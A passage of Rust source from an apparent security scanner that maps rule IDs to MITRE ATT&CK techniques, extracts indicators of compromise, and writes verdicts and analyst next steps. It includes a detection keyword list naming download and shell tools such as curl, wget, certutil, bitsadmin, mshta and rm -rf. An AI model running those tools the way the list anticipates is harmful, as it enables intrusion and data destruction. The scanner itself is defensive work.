        || r == "dangerous.runtime-exec"
        || r == "dangerous.process-builder"
        || r == "ast.js-process-call"
        || r == "ast.py-process-call"
        || r == "android.runtime-exec"
        || r == "android.process-builder"
        || r == "build.makefile-shell"
        || r == "config.ci-shell-command";
    if process {
        add("execution", "T1059", "Command and Scripting Interpreter");
        if r.contains("powershell") {
            add("execution", "T1059.001", "PowerShell");
        }
    }
    if r == "dangerous.exec-eval"
        || r == "ast.js-dangerous-call"
        || r == "ast.py-dangerous-call"
        || r.ends_with("-tainted-sink")
        || (r.starts_with("obfuscation.")
            && (r.contains("eval")
                || r.contains("exec")
                || r.contains("compile")
                || r.contains("powershell")))
    {
        add("execution", "T1059", "Command and Scripting Interpreter");
        add("defense-evasion", "T1027", "Obfuscated Files or Information");
    }
    if r.starts_with("obfuscation.") || r.starts_with("polyglot.") || r.contains("encoded") {
        add("defense-evasion", "T1027", "Obfuscated Files or Information");
        if r.contains("base64") || r.contains("eval-base64") || r.contains("exec-decode") {
            add(
                "defense-evasion",
                "T1140",
                "Deobfuscate/Decode Files or Information",
            );
        }
    }
    if r.starts_with("dangerous.lolbin") {
        add("defense-evasion", "T1218", "System Binary Proxy Execution");
        add("execution", "T1059", "Command and Scripting Interpreter");
    }
    if r == "dangerous.powershell-iex"
        || r == "dangerous.powershell-encoded"
        || r == "dangerous.powershell-hidden"
        || r == "dangerous.powershell-download"
        || r == "dangerous.powershell-b64"
    {
        add("execution", "T1059.001", "PowerShell");
    }
    if r.starts_with("secrets.") || r.contains("hardcoded-secret") || r.contains("private-key") {
        add("credential-access", "T1552", "Unsecured Credentials");
        if r.contains("private-key") {
            add("credential-access", "T1552.004", "Private Keys");
        }
    }
    if r == "build.npm-script" || r == "build.setuppy-exec" {
        add("persistence", "T1546", "Event Triggered Execution");
        add("supply-chain", "T1195", "Supply Chain Compromise");
    }
    if r.starts_with("windows.reg-persistence") || r.starts_with("windows.task") {
        add("persistence", "T1547", "Boot or Logon Autostart Execution");
    }
    if r.contains("privileged")
        || r.contains("dockerfile-root")
        || r.contains("docker-socket")
        || r.starts_with("config.kubernetes")
        || r.starts_with("config.docker")
    {
        add("privilege-escalation", "T1611", "Escape to Host");
        add("privilege-escalation", "T1610", "Deploy Container");
    }
    if r.starts_with("deps.")
        || r.starts_with("config.ci-")
        || r.contains("unpinned")
        || r.contains("remote-include")
    {
        add("supply-chain", "T1195", "Supply Chain Compromise");
    }
    if r.starts_with("dangerous.network")
        || r.starts_with("intel.")
        || r.contains("powershell-download")
        || r.contains("download")
    {
        add("command-and-control", "T1071", "Application Layer Protocol");
        if r.contains("download") || r.starts_with("intel.") {
            add("command-and-control", "T1105", "Ingress Tool Transfer");
        }
    }
    if r == "dangerous.fs-rmtree" || r.contains("destructive") {
        add("impact", "T1485", "Data Destruction");
    }
    if r == "dangerous.fs-chmod" {
        add(
            "defense-evasion",
            "T1222",
            "File and Directory Permissions Modification",
        );
    }
    if r.contains("zip-bomb") {
        add("impact", "T1499", "Endpoint Denial of Service");
    }
    if r.starts_with("document.")
        || r.starts_with("windows.lnk")
        || r.starts_with("windows.reg-suspicious")
    {
        add("execution", "T1204", "User Execution");
    }
    if r.starts_with("windows.lnk-remote-target") {
        add("command-and-control", "T1105", "Ingress Tool Transfer");
    }
    if out.is_empty() {
        out.push((
            "custom-detection",
            "CUSTOM",
            "External or custom detection",
        ));
    }
    out
}

struct TacticAccum {
    findings: usize,
    highest: Severity,
    rules: BTreeSet<String>,
    techniques: BTreeSet<(String, String)>,
}

fn summarize_tactics(findings: &[Finding]) -> Vec<TacticSummary> {
    let mut by_tactic: BTreeMap<&'static str, TacticAccum> = BTreeMap::new();
    for finding in findings {
        for (tactic, technique_id, technique_name) in tactics_for_rule(&finding.rule) {
            let entry = by_tactic.entry(tactic).or_insert_with(|| TacticAccum {
                findings: 0,
                highest: Severity::Info,
                rules: BTreeSet::new(),
                techniques: BTreeSet::new(),
            });
            entry.findings += 1;
            if finding.severity > entry.highest {
                entry.highest = finding.severity;
            }
            entry.rules.insert(finding.rule.clone());
            entry
                .techniques
                .insert((technique_id.to_string(), technique_name.to_string()));
        }
    }
    let mut list: Vec<TacticSummary> = by_tactic
        .into_iter()
        .map(|(id, data)| TacticSummary {
            id,
            name: tactic_name(id),
            findings: data.findings,
            highest_severity: data.highest.as_str().to_string(),
            rules: data.rules.into_iter().take(12).collect(),
            techniques: data
                .techniques
                .into_iter()
                .map(|(id, name)| TechniqueRef { id, name })
                .collect(),
        })
        .collect();
    list.sort_by(|a, b| {
        severity_rank(&b.highest_severity)
            .cmp(&severity_rank(&a.highest_severity))
            .then_with(|| b.findings.cmp(&a.findings))
            .then_with(|| a.name.cmp(b.name))
    });
    list
}

struct IocRegex {
    url: Regex,
    ipv4: Regex,
    email: Regex,
    md5: Regex,
    sha1: Regex,
    sha256: Regex,
}

fn ioc_regex() -> &'static IocRegex {
    static RE: OnceLock<IocRegex> = OnceLock::new();
    RE.get_or_init(|| IocRegex {
        url: Regex::new(r#"(?i)\b(?:https?|ftp|wss?)://[^\s"'`<>)\]}]+"#).unwrap(),
        ipv4: Regex::new(
            r"\b(?:(?:25[0-5]|2[0-4]\d|1?\d?\d)\.){3}(?:25[0-5]|2[0-4]\d|1?\d?\d)\b",
        )
        .unwrap(),
        email: Regex::new(r"(?i)\b[A-Za-z0-9._%+-]+@[A-Za-z0-9.-]+\.[A-Za-z]{2,}\b").unwrap(),
        md5: Regex::new(r"(?i)\b[a-f0-9]{32}\b").unwrap(),
        sha1: Regex::new(r"(?i)\b[a-f0-9]{40}\b").unwrap(),
        sha256: Regex::new(r"(?i)\b[a-f0-9]{64}\b").unwrap(),
    })
}

fn extract_indicators(findings: &[Finding], target_path: &Path, is_dir: bool) -> Indicators {
    let mut text_sources: Vec<String> = Vec::new();
    for finding in findings {
        if let Some(snippet) = &finding.snippet {
            text_sources.push(snippet.clone());
        }
        if !finding.message.is_empty() && finding.message.len() < 500 {
            text_sources.push(finding.message.clone());
        }
    }
    // For a single file target, also inventory indicators from the file itself
    // (bounded to 2 MB) so the analyst gets URLs even if no rule matched them.
    if !is_dir {
        if let Ok(meta) = std::fs::metadata(target_path) {
            if meta.len() <= 2 * 1024 * 1024 {
                if let Ok(content) = std::fs::read_to_string(target_path) {
                    text_sources.push(content);
                }
            }
        }
    }

    let regex = ioc_regex();
    let mut urls: BTreeSet<String> = BTreeSet::new();
    let mut domains: BTreeSet<String> = BTreeSet::new();
    let mut ips: BTreeSet<String> = BTreeSet::new();
    let mut emails: BTreeSet<String> = BTreeSet::new();
    let mut hashes: BTreeSet<String> = BTreeSet::new();
    let mut commands: BTreeSet<String> = BTreeSet::new();

    for text in &text_sources {
        for mat in regex.url.find_iter(text) {
            let raw = mat.as_str();
            let cleaned = raw
                .trim_end_matches(|c: char| {
                    matches!(c, '.' | ',' | ';' | ':' | '!' | '?' | '"' | '\'')
                })
                .trim_end_matches(')');
            if cleaned.len() < 8 {
                continue;
            }
            if let Some(host) = url_host(cleaned) {
                let host_lower = host.to_ascii_lowercase();
                if !host_lower.is_empty() && !regex.ipv4.is_match(&host_lower) {
                    domains.insert(host_lower);
                }
            }
            urls.insert(cleaned.to_string());
            if urls.len() >= 100 {
                break;
            }
        }
        for mat in regex.ipv4.find_iter(text) {
            ips.insert(mat.as_str().to_string());
            if ips.len() >= 100 {
                break;
            }
        }
        for mat in regex.email.find_iter(text) {
            emails.insert(mat.as_str().to_string());
            if emails.len() >= 50 {
                break;
            }
        }
        for mat in regex.sha256.find_iter(text) {
            hashes.insert(mat.as_str().to_ascii_lowercase());
            if hashes.len() >= 100 {
                break;
            }
        }
        for re in [&regex.md5, &regex.sha1] {
            for mat in re.find_iter(text) {
                hashes.insert(mat.as_str().to_ascii_lowercase());
                if hashes.len() >= 100 {
                    break;
                }
            }
        }
        let lower = text.to_ascii_lowercase();
        const COMMAND_MARKERS: &[&str] = &[
            "curl ",
            "wget ",
            "powershell",
            "cmd /c",
            "cmd.exe",
            "bash -c",
            "sh -c",
            "eval(",
            "os.system",
            "subprocess",
            "chmod ",
            "rm -rf",
            "certutil",
            "bitsadmin",
            "regsvr32",
            "mshta",
            "rundll32",
        ];
        if COMMAND_MARKERS.iter().any(|marker| lower.contains(marker)) {
            for line in text.lines() {
                let line_lower = line.to_ascii_lowercase();
                if COMMAND_MARKERS.iter().any(|marker| line_lower.contains(marker)) {
                    let trimmed: String = line.trim().chars().take(240).collect();
                    if !trimmed.is_empty() {
                        commands.insert(trimmed);
                    }
                }
            }
        }
    }

    Indicators {
        urls: urls.into_iter().take(100).collect(),
        domains: domains.into_iter().take(100).collect(),
        ip_addresses: ips.into_iter().take(100).collect(),
        emails: emails.into_iter().take(50).collect(),
        file_hashes: hashes.into_iter().take(100).collect(),
        suspicious_commands: commands.into_iter().take(25).collect(),
    }
}

fn url_host(url: &str) -> Option<String> {
    let rest = url.split_once("://")?.1;
    let authority = rest.split(['/', '?', '#']).next()?;
    let host_port = authority.rsplit('@').next().unwrap_or(authority);
    let host = if host_port.starts_with('[') {
        host_port
            .split(']')
            .next()
            .map(|h| format!("{h}]"))?
    } else {
        host_port
            .split(':')
            .next()
            .unwrap_or(host_port)
            .to_string()
    };
    if host.is_empty() {
        None
    } else {
        Some(host)
    }
}

fn summarize_dependencies(
    dependencies: &[Dependency],
    files: &[PathBuf],
    findings: &[Finding],
) -> DependencyOverview {
    let mut by_ecosystem: BTreeMap<String, usize> = BTreeMap::new();
    let mut unique: BTreeSet<(String, String, String)> = BTreeSet::new();
    for dep in dependencies {
        *by_ecosystem.entry(dep.ecosystem.clone()).or_insert(0) += 1;
        unique.insert((
            dep.ecosystem.clone(),
            dep.name.clone(),
            dep.version.clone(),
        ));
    }
    let dependency_findings: Vec<&Finding> = findings
        .iter()
        .filter(|f| f.rule.starts_with("deps."))
        .collect();
    let highest_risk_severity = dependency_findings
        .iter()
        .map(|f| f.severity)
        .max()
        .map(|s| s.as_str().to_string());

    let mut manifests: Vec<String> = files
        .iter()
        .filter(|file| is_manifest_file(file))
        .map(|file| file.display().to_string())
        .collect();
    manifests.sort();
    manifests.truncate(40);

    let mut packages: Vec<DependencyEntry> = unique
        .iter()
        .map(|(ecosystem, name, version)| DependencyEntry {
            ecosystem: ecosystem.clone(),
            name: name.clone(),
            version: version.clone(),
        })
        .collect();
    packages.sort_by(|a, b| {
        a.ecosystem
            .cmp(&b.ecosystem)
            .then_with(|| a.name.cmp(&b.name))
            .then_with(|| a.version.cmp(&b.version))
    });
    packages.truncate(30);

    DependencyOverview {
        total: dependencies.len(),
        unique: unique.len(),
        by_ecosystem,
        manifests,
        packages,
        risk_findings: dependency_findings.len(),
        highest_risk_severity,
    }
}

fn is_manifest_file(path: &Path) -> bool {
    let name = path
        .file_name()
        .and_then(|n| n.to_str())
        .unwrap_or("")
        .to_lowercase();
    matches!(
        name.as_str(),
        "package.json"
            | "package-lock.json"
            | "yarn.lock"
            | "pnpm-lock.yaml"
            | "npm-shrinkwrap.json"
            | "cargo.toml"
            | "cargo.lock"
            | "requirements.txt"
            | "pyproject.toml"
            | "poetry.lock"
            | "pipfile"
            | "pipfile.lock"
            | "go.mod"
            | "go.sum"
            | "pom.xml"
            | "build.gradle"
            | "build.gradle.kts"
            | "gemfile"
            | "gemfile.lock"
            | "composer.json"
            | "composer.lock"
    )
}

fn summarize_findings(findings: &[Finding]) -> FindingsOverview {
    let mut by_severity: BTreeMap<String, usize> = BTreeMap::new();
    for sev in [
        Severity::Critical,
        Severity::High,
        Severity::Medium,
        Severity::Low,
        Severity::Info,
    ] {
        by_severity.insert(sev.as_str().to_string(), 0);
    }
    let mut by_category: BTreeMap<String, usize> = BTreeMap::new();
    let mut rule_counts: BTreeMap<&str, (usize, Severity, &str)> = BTreeMap::new();
    let mut highest: Option<Severity> = None;

    for finding in findings {
        *by_severity
            .entry(finding.severity.as_str().to_string())
            .or_insert(0) += 1;
        *by_category.entry(finding.category.clone()).or_insert(0) += 1;
        let entry = rule_counts
            .entry(finding.rule.as_str())
            .or_insert((0, finding.severity, finding.category.as_str()));
        entry.0 += 1;
        if finding.severity > entry.1 {
            entry.1 = finding.severity;
        }
        if highest.map(|h| finding.severity > h).unwrap_or(true) {
            highest = Some(finding.severity);
        }
    }

    let mut top_rules: Vec<RuleCount> = rule_counts
        .into_iter()
        .map(|(rule, (count, severity, category))| RuleCount {
            rule: rule.to_string(),
            count,
            highest_severity: severity.as_str().to_string(),
            category: category.to_string(),
        })
        .collect();
    top_rules.sort_by(|a, b| {
        b.count
            .cmp(&a.count)
            .then_with(|| {
                severity_rank(&b.highest_severity).cmp(&severity_rank(&a.highest_severity))
            })
            .then_with(|| a.rule.cmp(&b.rule))
    });
    top_rules.truncate(12);

    FindingsOverview {
        total: findings.len(),
        highest_severity: highest.map(|s| s.as_str().to_string()),
        by_severity,
        by_category,
        top_rules,
    }
}

fn priority_findings(findings: &[Finding]) -> Vec<Finding> {
    let mut sorted: Vec<&Finding> = findings.iter().collect();
    sorted.sort_by(|a, b| {
        b.severity
            .cmp(&a.severity)
            .then_with(|| {
                b.confidence
                    .partial_cmp(&a.confidence)
                    .unwrap_or(std::cmp::Ordering::Equal)
            })
            .then_with(|| a.rule.cmp(&b.rule))
            .then_with(|| a.location.path.cmp(&b.location.path))
            .then_with(|| a.location.line.cmp(&b.location.line))
    });
    sorted.into_iter().take(12).cloned().collect()
}

fn affected_files(findings: &[Finding]) -> Vec<AffectedFile> {
    let mut files: BTreeMap<String, (usize, Severity)> = BTreeMap::new();
    for finding in findings {
        let entry = files
            .entry(finding.location.path.clone())
            .or_insert((0, finding.severity));
        entry.0 += 1;
        if finding.severity > entry.1 {
            entry.1 = finding.severity;
        }
    }
    let mut list: Vec<AffectedFile> = files
        .into_iter()
        .map(|(path, (count, severity))| {
            let sha256 = if Path::new(&path).is_file() {
                sha256_file(Path::new(&path))
            } else {
                None
            };
            AffectedFile {
                path,
                findings: count,
                highest_severity: severity.as_str().to_string(),
                sha256,
            }
        })
        .collect();
    list.sort_by(|a, b| {
        severity_rank(&b.highest_severity)
            .cmp(&severity_rank(&a.highest_severity))
            .then_with(|| b.findings.cmp(&a.findings))
            .then_with(|| a.path.cmp(&b.path))
    });
    list.truncate(25);
    list
}

fn severity_rank(severity: &str) -> u8 {
    match severity.to_ascii_lowercase().as_str() {
        "critical" => 4,
        "high" => 3,
        "medium" => 2,
        "low" => 1,
        _ => 0,
    }
}

#[allow(clippy::too_many_arguments)]
fn build_summary(
    name: &str,
    is_dir: bool,
    file_count: usize,
    total_size: u64,
    inventory: &InventoryOverview,
    verdict: Verdict,
    score: u8,
    findings: &FindingsOverview,
    blocking: &[Finding],
) -> String {
    let kind = if is_dir { "Repository" } else { "File" };
    let size = human_bytes(total_size);
    let mut out = if is_dir {
        let langs = inventory
            .languages
            .iter()
            .take(3)
            .map(|l| l.language.as_str())
            .collect::<Vec<_>>()
            .join(", ");
        if langs.is_empty() {
            format!(
                "{kind} '{name}' ({file_count} files, {size}): {} risk score {score}/100.",
                verdict.as_str()
            )
        } else {
            format!(
                "{kind} '{name}' ({file_count} files, {size}; top languages: {langs}): {} risk score {score}/100.",
                verdict.as_str()
            )
        }
    } else {
        format!(
            "{kind} '{name}' ({size}): {} risk score {score}/100.",
            verdict.as_str()
        )
    };
    if verdict == Verdict::Block && !blocking.is_empty() {
        let first = &blocking[0];
        out.push_str(&format!(
            " {} blocking critical signal(s); top blocker: {} at {}{}.",
            blocking.len(),
            first.rule,
            first.location.path,
            first
                .location
                .line
                .map(|l| format!(":{}", l))
                .unwrap_or_default()
        ));
    } else if findings.total == 0 {
        out.push_str(" No findings were reported.");
    } else {
        let top = findings
            .top_rules
            .iter()
            .take(3)
            .map(|r| format!("{} ({})", r.rule, r.count))
            .collect::<Vec<_>>()
            .join(", ");
        out.push_str(&format!(
            " {} finding(s); highest severity {}; top signals: {}. No qualifying Critical malware/secret signal triggered BLOCK.",
            findings.total,
            findings.highest_severity.as_deref().unwrap_or("none"),
            top
        ));
    }
    out
}

fn human_bytes(bytes: u64) -> String {
    if bytes >= 1024 * 1024 * 1024 {
        format!("{:.2} GB", bytes as f64 / (1024.0 * 1024.0 * 1024.0))
    } else if bytes >= 1024 * 1024 {
        format!("{:.2} MB", bytes as f64 / (1024.0 * 1024.0))
    } else if bytes >= 1024 {
        format!("{:.1} KB", bytes as f64 / 1024.0)
    } else {
        format!("{} B", bytes)
    }
}

fn classify_location(finding: &Finding) -> String {
    match finding.location.line {
        Some(line) => format!("{}:{}", finding.location.path, line),
        None => finding.location.path.clone(),
    }
}

fn explain_verdict(
    verdict: Verdict,
    score: u8,
    findings: &[Finding],
    hidden_findings: usize,
    overview: &FindingsOverview,
    details: &risk::ScoreDetails,
) -> Vec<String> {
    let blocking: Vec<&Finding> = findings
        .iter()
        .filter(|finding| risk::is_blocking(finding))
        .collect();

    if verdict == Verdict::Block {
        let mut reasons = Vec::new();
        for finding in blocking.iter().take(3) {
            reasons.push(format!(
                "Critical {} at {} (confidence {:.2}) is in the malware/exposure bucket and requires BLOCK.",
                finding.rule,
                classify_location(finding),
                finding.confidence
            ));
        }
        if blocking.len() > 3 {
            reasons.push(format!(
                "{} additional blocking critical signal(s) were reported.",
                blocking.len() - 3
            ));
        }
        if hidden_findings > 0 {
            reasons.push(format!(
                "{hidden_findings} lower-severity finding(s) were hidden from the displayed findings by --min-severity; the verdict still considered them."
            ));
        }
        let non_blocking = findings.len() - blocking.len();
        if non_blocking > 0 {
            reasons.push(format!(
                "The remaining {} finding(s) are contextual evidence and did not determine BLOCK.",
                non_blocking
            ));
        }
        return reasons;
    }

    let mut reasons = Vec::new();
    let bucket_summary = details
        .buckets
        .iter()
        .filter(|bucket| bucket.findings > 0)
        .map(|bucket| {
            format!(
                "{} {}/{} pts ({} signal(s))",
                bucket.label, bucket.capped_points, bucket.cap, bucket.findings
            )
        })
        .collect::<Vec<_>>()
        .join("; ");
    reasons.push(format!(
        "Risk score {score}/100 comes from {} deduplicated signal(s) across {} finding(s).",
        details.deduplicated_signals,
        findings.len()
    ));
    if !bucket_summary.is_empty() {
        reasons.push(format!("Score buckets: {bucket_summary}."));
    }
    reasons.push(format!(
        "No qualifying Critical signal in the malware/exposure bucket (confidence >= 0.70) was found, so BLOCK is not required; highest severity is {}.",
        overview.highest_severity.as_deref().unwrap_or("none")
    ));
    if let Some(rule) = overview.top_rules.first() {
        reasons.push(format!(
            "Most frequent rule: {} ({} finding(s), highest severity {}).",
            rule.rule, rule.count, rule.highest_severity
        ));
    }
    if hidden_findings > 0 {
        reasons.push(format!(
            "{hidden_findings} lower-severity finding(s) were hidden from the displayed findings by --min-severity; the score and verdict still considered them."
        ));
    }
    match verdict {
        Verdict::Safe => reasons.push("Score is in the SAFE range (0-10).".to_string()),
        Verdict::Review => {
            reasons.push("Score is in the REVIEW range (11-40); inspect before executing.".to_string())
        }
        Verdict::Unsafe => reasons.push(
            "Multiple independent signals pushed the score above 40 (UNSAFE); do not execute without review."
                .to_string(),
        ),
        Verdict::Block => {}
    }
    reasons
}

fn build_next_steps(verdict: Verdict, findings: &[Finding], flags: &ScanFlags<'_>) -> Vec<String> {
    let mut steps: Vec<String> = Vec::new();
    let add = |steps: &mut Vec<String>, text: String| {
        if !steps.contains(&text) {
            steps.push(text);
        }
    };
    let has_prefix = |prefix: &str| findings.iter().any(|f| f.rule.starts_with(prefix));
    let has_rule = |rule: &str| findings.iter().any(|f| f.rule == rule);

    match verdict {
        Verdict::Block => {
            add(
                &mut steps,
                "Do not execute or install this target. Treat it as untrusted until the blocking critical signal is disproven."
                    .to_string(),
            );
            add(
                &mut steps,
                "Quarantine the file/repository and preserve hashes and logs as evidence before any cleanup."
                    .to_string(),
            );
        }
        Verdict::Unsafe => {
            add(
                &mut steps,
                "Do not run this target on a workstation or CI runner until the highest-risk findings are reviewed."
                    .to_string(),
            );
            add(
                &mut steps,
                "Run only in an isolated sandbox/VM with network monitoring after static review."
                    .to_string(),
            );
        }
        Verdict::Review => {
            add(
                &mut steps,
                "Review the priority findings and confirm whether the risky calls are expected for this project."
                    .to_string(),
            );
            add(
                &mut steps,
                "Prefer static review first; if execution is required, use an isolated sandbox with network restricted."
                    .to_string(),
            );
        }
        Verdict::Safe => {
            add(
                &mut steps,
                "No blocking signal was found, but continue to treat unknown third-party code as untrusted and run it in a sandbox."
                    .to_string(),
            );
        }
    }

    if has_prefix("secrets.") || has_rule("build.ci-hardcoded-secret") {
        add(
            &mut steps,
            "Rotate or revoke the exposed credential now, remove it from source and git history, and move it to a secret manager."
                .to_string(),
        );
    }
    if has_prefix("obfuscation.") || has_prefix("deobfuscated") {
        add(
            &mut steps,
            "Decode/deobfuscate the payload and review the recovered code path before allowing execution."
                .to_string(),
        );
    }
    if has_prefix("deps.") {
        add(
            &mut steps,
            "Upgrade vulnerable dependencies, regenerate lockfiles, and verify integrity hashes and package sources."
                .to_string(),
        );
    }
    if has_rule("build.npm-script") || has_rule("build.setuppy-exec") {
        add(
            &mut steps,
            "Review or disable package install hooks (preinstall/install/postinstall/setup.py) before installing dependencies."
                .to_string(),
        );
    }
    if has_prefix("config.kubernetes")
        || has_rule("config.docker-privileged")
        || has_rule("build.dockerfile-privileged")
        || has_rule("build.dockerfile-root")
    {
        add(
            &mut steps,
            "Remove privileged/root container settings and unnecessary host mounts or Docker socket exposure."
                .to_string(),
        );
    }
    if findings.iter().any(|f| f.rule.ends_with("-tainted-sink"))
        || has_rule("dangerous.exec-eval")
        || has_rule("dangerous.child-process")
        || has_rule("dangerous.subprocess")
        || has_rule("dangerous.system-call")
        || has_rule("dangerous.os-system")
    {
        add(
            &mut steps,
            "Trace user-controlled input into process/eval sinks; use argument arrays, strict input validation, and avoid shell=True/eval."
                .to_string(),
        );
    }
    if has_prefix("intel.")
        || findings
            .iter()
            .any(|f| f.rule.starts_with("dangerous.network"))
    {
        add(
            &mut steps,
            "Review the listed URLs/domains/IPs and block confirmed command-and-control or staging indicators at the network boundary."
                .to_string(),
        );
    }
    if has_prefix("archive.") || has_prefix("document.") || has_prefix("windows.lnk") {
        add(
            &mut steps,
            "Treat archives, documents, and shortcut files as untrusted containers; inspect embedded macros/objects in a sandbox."
                .to_string(),
        );
    }
    if !flags.deep {
        add(
            &mut steps,
            "Run with --deep on git repositories to include git-history scanning for secrets and malicious commits."
                .to_string(),
        );
    }
    if !flags.sandbox {
        add(
            &mut steps,
            "Use --sandbox (in an isolated environment) when runtime behavior or network indicators must be confirmed."
                .to_string(),
        );
    }
    if !flags.intel {
        add(
            &mut steps,
            "Enable --intel with an updated cache to match observed URLs/hosts against threat-intelligence feeds."
                .to_string(),
        );
    }
    steps.truncate(10);
    steps
}

fn build_coverage(
    target_path: &Path,
    findings: &[Finding],
    hidden_findings: usize,
    flags: &ScanFlags<'_>,
) -> CoverageInfo {
    let mut limitations = Vec::new();
    if target_path.is_dir() && !flags.deep {
        limitations.push(
            "Git history was not scanned; rerun with --deep to include historical commits."
                .to_string(),
        );
    }
    if !flags.sandbox || !flags.sandbox_executed {
        limitations.push(
            "No dynamic execution was performed; findings are static evidence only.".to_string(),
        );
    }
    if flags.offline {
        limitations.push(
            "Offline mode was used; vulnerability/intel lookups relied on local cache only."
                .to_string(),
        );
    }
    if !flags.intel {
        limitations.push("Threat-intelligence feed matching was not enabled (--intel).".to_string());
    }
    limitations.push(format!(
        "Dependency/build/vendor directories skipped by default: {}.",
        crate::analysis::walker::skipped_directories().join(", ")
    ));
    if hidden_findings > 0 {
        limitations.push(format!(
            "{hidden_findings} finding(s) were hidden from the findings array by --min-severity {}, but the verdict still uses all findings.",
            flags.min_severity
        ));
    }
    if flags.has_baseline {
        limitations.push(format!(
            "Baseline comparison: {} new and {} resolved finding(s) relative to the saved report.",
            flags.baseline_new, flags.baseline_resolved
        ));
    }
    if findings.iter().any(|f| f.rule.starts_with("document.")) {
        limitations.push(
            "Document/archive checks are static; open suspicious files only in a sandbox with macros disabled."
                .to_string(),
        );
    }

    CoverageInfo {
        deep: flags.deep,
        sandbox_requested: flags.sandbox,
        sandbox_executed: flags.sandbox_executed,
        offline: flags.offline,
        intel: flags.intel,
        max_size_mb: flags.max_size_mb,
        skipped_directories: crate::analysis::walker::skipped_directories().to_vec(),
        suppressed_findings: flags.suppressed,
        baseline: BaselineOverview {
            compared: flags.has_baseline,
            new: flags.baseline_new,
            resolved: flags.baseline_resolved,
        },
        limitations,
    }
}

/// Plain-text rendering of the analyst overview for CLI reports.
pub fn render_text(overview: &Overview) -> String {
    use std::fmt::Write as _;
    let mut out = String::new();
    let _ = writeln!(out, "=== Analyst overview ===");
    let _ = writeln!(out, "{}", overview.summary);

    let target = &overview.target;
    let _ = writeln!(out);
    let _ = writeln!(out, "Target identity");
    let _ = writeln!(out, "  path: {}", target.path);
    let _ = writeln!(
        out,
        "  kind: {} ({}, {} file(s), {})",
        target.kind,
        target.name,
        target.files_scanned,
        human_bytes(target.size_bytes)
    );
    if !target.file_types.is_empty() {
        let types = target
            .file_types
            .iter()
            .map(|(k, v)| format!("{k}={v}"))
            .collect::<Vec<_>>()
            .join(", ");
        let _ = writeln!(out, "  file types: {types}");
    }
    if let Some(file) = &target.file {
        let _ = writeln!(
            out,
            "  file: type={}, extension={}, lines={}, entropy={}, executable={}, hidden={}",
            file.file_type,
            file.extension.as_deref().unwrap_or("-"),
            file.lines
                .map(|l| l.to_string())
                .unwrap_or_else(|| "-".to_string()),
            file.entropy
                .map(|e| format!("{e:.3}"))
                .unwrap_or_else(|| "-".to_string()),
            file.executable,
            file.hidden
        );
        if let Some(hash) = &file.sha256 {
            let _ = writeln!(out, "  sha256: {hash}");
        }
        if let Some(hash) = &file.sha1 {
            let _ = writeln!(out, "  sha1:   {hash}");
        }
        if let Some(hash) = &file.md5 {
            let _ = writeln!(out, "  md5:    {hash}");
        }
    }
    if let Some(git) = &target.git {
        let _ = writeln!(
            out,
            "  git: root={}, branch={}, head={}, origin={}",
            git.repository_root,
            git.branch.as_deref().unwrap_or("-"),
            git.head_commit.as_deref().unwrap_or("-"),
            git.remote_url.as_deref().unwrap_or("-")
        );
    }

    let scan = &overview.scan;
    let _ = writeln!(out);
    let _ = writeln!(out, "Scan coverage");
    let _ = writeln!(
        out,
        "  tool={} duration={}ms deep={} sandbox={} offline={} intel={} min-severity={} max-size={}MB",
        scan.tool_version,
        scan.duration_ms,
        scan.deep,
        scan.sandbox,
        scan.offline,
        scan.intel,
        scan.min_severity,
        scan.max_size_mb
    );
    let _ = writeln!(
        out,
        "  displayed={} suppressed-by-policy={} hidden-by-min-severity={}",
        scan.displayed_findings, scan.suppressed_findings, overview.risk.hidden_findings
    );
    let _ = writeln!(
        out,
        "  skipped directories: {}",
        overview.coverage.skipped_directories.join(", ")
    );
    if !overview.coverage.limitations.is_empty() {
        let _ = writeln!(out, "  limitations:");
        for item in &overview.coverage.limitations {
            let _ = writeln!(out, "    - {item}");
        }
    }

    let risk = &overview.risk;
    let _ = writeln!(out);
    let _ = writeln!(
        out,
        "Risk breakdown: {} (score {}/100, {} deduplicated signal(s))",
        risk.verdict, risk.score, risk.deduplicated_signals
    );
    for bucket in &risk.buckets {
        if bucket.findings == 0 {
            continue;
        }
        let _ = writeln!(
            out,
            "  - {}: {}/{} pts (raw {}, {} signal(s)) - {}",
            bucket.label, bucket.capped_points, bucket.cap, bucket.raw_points, bucket.findings, bucket.description
        );
    }
    if !overview.verdict_reasons.is_empty() {
        let _ = writeln!(out, "  verdict reasons:");
        for reason in &overview.verdict_reasons {
            let _ = writeln!(out, "    - {reason}");
        }
    }

    let present_caps: Vec<&CapabilitySummary> = overview
        .capabilities
        .iter()
        .filter(|cap| cap.present)
        .collect();
    let _ = writeln!(out);
    let _ = writeln!(out, "Capabilities and attack surface");
    if present_caps.is_empty() {
        let _ = writeln!(out, "  none detected");
    }
    for cap in present_caps {
        let _ = writeln!(
            out,
            "  - {}: {} finding(s), highest={} - {}",
            cap.label,
            cap.findings,
            cap.highest_severity.as_deref().unwrap_or("-"),
            cap.description
        );
        if !cap.rules.is_empty() {
            let _ = writeln!(out, "    rules: {}", cap.rules.join(", "));
        }
    }

    let _ = writeln!(out);
    let _ = writeln!(out, "MITRE ATT&CK-style tactics");
    if overview.tactics.is_empty() {
        let _ = writeln!(out, "  none mapped");
    }
    for tactic in &overview.tactics {
        let techniques = tactic
            .techniques
            .iter()
            .map(|t| format!("{} ({})", t.id, t.name))
            .collect::<Vec<_>>()
            .join(", ");
        let _ = writeln!(
            out,
            "  - {}: {} finding(s), highest={}; techniques: {}",
            tactic.name,
            tactic.findings,
            tactic.highest_severity,
            if techniques.is_empty() { "-" } else { &techniques }
        );
        if !tactic.rules.is_empty() {
            let _ = writeln!(out, "    rules: {}", tactic.rules.join(", "));
        }
    }

    let ind = &overview.indicators;
    let _ = writeln!(out);
    let _ = writeln!(out, "Indicators of compromise");
    let has_iocs = !ind.urls.is_empty()
        || !ind.domains.is_empty()
        || !ind.ip_addresses.is_empty()
        || !ind.emails.is_empty()
        || !ind.file_hashes.is_empty()
        || !ind.suspicious_commands.is_empty();
    if !has_iocs {
        let _ = writeln!(out, "  none extracted");
    }
    let _ = write_ioc_list(&mut out, "URLs", &ind.urls);
    let _ = write_ioc_list(&mut out, "Domains", &ind.domains);
    let _ = write_ioc_list(&mut out, "IP addresses", &ind.ip_addresses);
    let _ = write_ioc_list(&mut out, "Email addresses", &ind.emails);
    let _ = write_ioc_list(&mut out, "File hashes", &ind.file_hashes);
    let _ = write_ioc_list(&mut out, "Suspicious commands", &ind.suspicious_commands);

    let inv = &overview.inventory;
    let _ = writeln!(out);
    let _ = writeln!(out, "Repository / file inventory");
    let _ = writeln!(
        out,
